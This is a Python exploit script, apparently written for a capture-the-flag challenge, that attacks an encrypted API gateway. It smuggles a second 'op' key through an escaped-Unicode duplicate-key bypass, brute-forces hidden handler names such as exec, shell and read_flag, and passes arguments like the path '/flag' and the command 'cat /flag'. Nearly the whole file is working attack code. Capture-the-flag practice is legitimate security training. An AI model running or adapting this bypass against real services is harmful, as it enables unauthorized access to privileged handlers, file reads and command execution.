#!/usr/bin/env python3
"""Call top candidate handler names via the escaped-key bypass with kitchen-sink args
(in case a handler exists but rejects empty args with the same 400 bad envelope)."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

TOP = ["read", "read_file", "read_flag", "get_flag", "flag", "flag_read", "read_archive", "archive",
       "archive_read", "read_box", "box", "read_box_file", "read_box_file", "exec", "shell", "run",
       "cmd", "debug", "export", "dump", "logs", "env", "config", "token", "operator", "operator_token",
       "access", "operator_access", "whoami", "me", "nodes", "metrics", "rules", "telemetry", "history",
       "incident", "review", "report", "secret", "key", "keys", "file", "files", "list", "cat",
       "read_telemetry", "telemetry_read", "archive_query", "search_archive", "archive_search",
       "operator_read", "operator_only", "operator_status", "read_node", "node_read"]

ARGS = {"path": "/flag", "file": "/flag", "filename": "/flag", "name": "flag", "target": "/flag",
        "node": "tele-a1", "host": "tele-a1", "metric": "flag", "q": "flag", "id": "flag",
        "key": "flag", "cmd": "cat /flag", "command": "cat /flag", "arg": "/flag", "p": "/flag"}

def call_raw(g, pt_bytes):
    g.seq += 1
    seq = g.seq
    iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:300]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    pt2 = g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"]))
    return st, pt2.decode()

def main():
    g = gw.Gateway(); g.boot()
    hits = 0
    for name in TOP:
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(ARGS) + '}').encode()
        try:
            st, body = call_raw(g, pt)
        except Exception as e:
            print("EXC", name, str(e)[:80], flush=True); time.sleep(2); continue
        if not (st == 400 and "bad envelope" in body):
            hits += 1
            print("HIT", name, "->", st, body[:400], flush=True)
        time.sleep(0.7)
    print("done hits", hits, flush=True)

if __name__ == '__main__':
    main()
